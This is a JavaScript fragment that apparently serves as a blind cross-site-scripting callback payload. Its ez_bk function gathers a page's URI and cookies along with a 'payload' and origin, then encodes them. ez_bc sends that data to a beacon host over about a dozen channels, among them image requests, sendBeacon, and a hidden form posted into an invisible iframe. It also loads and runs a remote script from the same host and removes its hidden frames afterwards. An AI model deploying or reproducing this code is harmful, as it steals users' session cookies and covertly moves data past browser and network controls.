function ez_bu(type, data) {
    var u = ez_bb + "/beacon/" + type + "/" + ez_bid;
    if (data) {
        u += "?d=" + data;
    }
    return u;
}

function ez_b64(s) {
    var c = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/", o = "", i = 0, n = s.length;
    while (i < n) {
        var a = s.charCodeAt(i++) & 255,
            b = i < n ? s.charCodeAt(i++) & 255 : NaN,
            d = i < n ? s.charCodeAt(i++) & 255 : NaN;
        o += c.charAt(a >> 2);
        o += c.charAt(((a & 3) << 4) | (isNaN(b) ? 0 : b >> 4));
        o += isNaN(b) ? "=" : c.charAt(((b & 15) << 2) | (isNaN(d) ? 0 : d >> 6));
        o += isNaN(d) ? "=" : c.charAt(d & 63);
    }
    return o;
}

function ez_bk(e) {
    try {
        var uri = ez_n(e && e.uri);
        var cookies = ("" + ez_n(e && e.cookies)).slice(0, 1024);
        var enc = function (o) {
            var raw = unescape(encodeURIComponent(ez_se(o)));
            var b = window.btoa ? window.btoa(raw) : ez_b64(raw);
            return b.replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
        };
        var build = function () {
            return enc({
                payload: ez_n(e && e.payload),
                origin: ez_n(e && e.origin),
                uri: uri,
                cookies: cookies
            });
        };
        var b = build();
        // Trim the longest fields first so a shortened signal still reaches the server
        while (b.length > 2000 && uri.length) {
            uri = uri.slice(0, Math.max(0, uri.length - 256));
            b = build();
        }
        while (b.length > 2000 && cookies.length) {
            cookies = cookies.slice(0, Math.max(0, cookies.length - 256));
            b = build();
        }
        return b.length > 2000 ? "" : b;
    } catch (t) {
        return "";
    }
}

function ez_bf(u) {
    try {
        if (window.fetch) {
            fetch(u, { mode: "no-cors", credentials: "omit" }).then(void 0, function () { });
        } else if (window.XMLHttpRequest) {
            var x = new XMLHttpRequest();
            x.open("GET", u, !0);
            x.send(null);
        }
    } catch (t) { }
}

function ez_bc(e) {
    try {
        var d = ez_bk(e);

        try { new Image().src = ez_bu("img", d); } catch (t) { }

        try {
            var cu = ez_bu("connect", d);
            if (navigator.sendBeacon) {
                navigator.sendBeacon(cu, "");
            } else {
                ez_bf(cu);
            }
        } catch (t) { }

        try {
            var l = document.createElement("link");
            l.rel = "stylesheet";
            l.href = ez_bu("css", "");
            (document.head || document.documentElement).appendChild(l);
        } catch (t) { }

        try {
            var st = document.createElement("style");
            st.appendChild(document.createTextNode('@font-face{font-family:ezb;src:url("' + ez_bu("font", "") + '")}'));
            (document.head || document.documentElement).appendChild(st);
        } catch (t) { }

        try {
            var sc = document.createElement("script");
            sc.src = ez_bu("script", "");
            (document.head || document.documentElement).appendChild(sc);
        } catch (t) { }

        try {
            var au = document.createElement("audio");
            au.src = ez_bu("media", "");
        } catch (t) { }

        try {
            var hide = function (n) {
                n.setAttribute("width", "0");
                n.setAttribute("height", "0");
                n.style.cssText = "position:absolute;width:0;height:0;border:0;visibility:hidden";
                (document.body || document.documentElement).appendChild(n);
                setTimeout(function () { try { n.parentNode.removeChild(n); } catch (t) { } }, 5e3);
            };
            var fr = document.createElement("iframe");
            fr.src = ez_bu("frame", "");
            hide(fr);
            var ob = document.createElement("object");
            ob.data = ez_bu("object", "");
            hide(ob);
        } catch (t) { }

        try {
            var pf = document.createElement("link");
            pf.rel = "prefetch";
            pf.href = ez_bu("prefetch", "");
            (document.head || document.documentElement).appendChild(pf);
        } catch (t) { }

        try {
            var pl = document.createElement("link");
            pl.rel = "preload";
            pl.as = "image";
            pl.href = ez_bu("preload", "");
            (document.head || document.documentElement).appendChild(pl);
        } catch (t) { }

        try {
            if (window.EventSource) {
                var es = new EventSource(ez_bu("eventsource", ""));
                es.onerror = function () { try { es.close(); } catch (t) { } };
            }
        } catch (t) { }

        try {
            var fi = document.createElement("iframe");
            fi.name = "ezbf";
            fi.style.cssText = "position:absolute;width:0;height:0;border:0;visibility:hidden";
            (document.body || document.documentElement).appendChild(fi);
            var fo = document.createElement("form");
            fo.method = "get";
            fo.action = ez_bu("form", "");
            fo.target = "ezbf";
            var fdi = document.createElement("input");
            fdi.type = "hidden";
            fdi.name = "d";
            fdi.value = d;
            fo.appendChild(fdi);
            (document.body || document.documentElement).appendChild(fo);
            fo.submit();
            setTimeout(function () { try { fo.parentNode.removeChild(fo); fi.parentNode.removeChild(fi); } catch (t) { } }, 5e3);
        } catch (t) { }

        ez_bf(ez_bu("manifest", ""));
        ez_bf(ez_bu("report", ""));
    } catch (t) { }
}
